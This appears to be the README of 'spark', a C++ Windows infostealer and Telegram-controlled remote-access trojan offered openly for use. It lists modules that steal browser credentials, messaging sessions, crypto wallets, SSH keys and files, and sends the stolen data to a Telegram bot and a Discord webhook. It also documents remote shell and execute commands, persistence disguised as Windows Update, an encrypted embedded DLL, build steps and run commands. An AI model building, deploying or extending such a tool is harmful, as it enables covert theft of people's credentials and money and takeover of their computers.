# spark

Windows agent in C++17: credential/data stealing + exfiltration + Telegram-controlled resident RAT, with optional mirrored exfiltration to Discord.

Two deployment formats sharing the same core (`SPARK_COMMON`):

- `spark.exe` — standalone executable.
- `spark.dll` — `rundll32 spark.dll,Run` (resident) / `rundll32 spark.dll,StealOnce` (single pass, no persistence, no residency).

## Modules

| Area | Module(s) |
|---|---|
| Chromium browsers (cookies, logins, history; AppBound v20 + Edge elevator) | `browser`, `appbound`, `inject`, `fhandle`, `abdec` |
| Gecko browsers (Firefox / Zen / Floorp / WaterFox / LibreWolf via NSS) | `gecko` |
| Telegram / Discord (sessions, tokens) | `tgsteal`, `dtoken`, `telegram`, `discord` |
| SSH, crypto wallets, Exodus, gaming | `ssh`, `crypto`, `exodus`, `gaming` |
| WiFi, VPN, mail, password managers, TOTP, corp | `wifi`, `vpn`, `mail`, `passman`, `totp`, `corp` |
| Files (Desktop / Documents / Downloads / USB) | `files` |
| Clipboard, screenshot, sysinfo, geo | `clipboard`, `screenshot`, `sysinfo`, `geo` |
| Packaging and exfiltration (single zip) | `package`, `report` |
| Resident RAT + persistence | `rat`, `stealpass` |

Networking (`net/`): `http` (WinHTTP), `multipart`. Utilities (`utils/`): `str`, `url`, `crypto`. Minimal in-house SQLite/JSON: `minidb`, `minijson`.

## RAT (Telegram)

On startup it acquires the single-instance mutex and, if a resident instance is already alive, exits immediately without doing anything (no steal pass, no persistence). Target addressing: `user`, `host`, `user@host` (case-insensitive), or `all` for broadcast.

Commands (`/help` lists them in the bot):

```text
/help
/shell <t> <command>            shell with sticky cwd (OEM to UTF-8 output)
/execute <t> [args] +attached exe
/steal <t>                      on-demand steal+exfil pass
/download <t> <remote_path>
/upload <t> [dest] +attached file
/shot <t>                       screenshot
/ps <t> | /kill <t> <pid>
/persist <t> [fix]
/update <t> +attached exe       replaces the binary and relaunches
/uninstall <t>
```

Persistence (best effort): copy under `%APPDATA%\Microsoft\Windows\Update\` (`wuauclt.exe` / `wuaueng.dll` in DLL mode) + `Run` key in HKCU (the DLL via `rundll32`). Single instance via the `Global\Microsoft_Windows_Update_Mutex` mutex: any new launch (`Run` or `StealOnce`) that finds the mutex held exits immediately.

## Configuration

`src/config.h`:

```cpp
inline const std::string TG_TOKEN = "...";   // bot token
inline const std::string TG_CHAT = "...";    // operator chat id
inline const std::string DC_WEBHOOK = "..."; // mirror webhook
inline const bool EXFIL_DC = true;           // false = Telegram only
```

## Build

Requires Windows with MSVC 2022 (`cl`, only for `abdec.dll`) and MinGW (`g++`). Output goes to `build/` (git-ignored, like `*.exe`/`*.dll`).

```powershell
.\build.ps1
```

Steps: builds `abdec.dll` → encrypts it into `build/abdec_blob.cpp` (`tools/enc_abdec.ps1`, embedded `kAbdec` array) → builds static `build/spark.exe` and `build/spark.dll` (`-static-libstdc++ -static-libgcc -s`).

Via CMake (same output):

```powershell
cmake -B build -G "MinGW Makefiles" ; cmake --build build
```

`tools/` also includes `tgtest.cpp` / `tgtest_google.cpp` (Telegram exfiltration tests).

## Usage

```cmd
spark.exe
rundll32 spark.dll,Run
rundll32 spark.dll,StealOnce
```
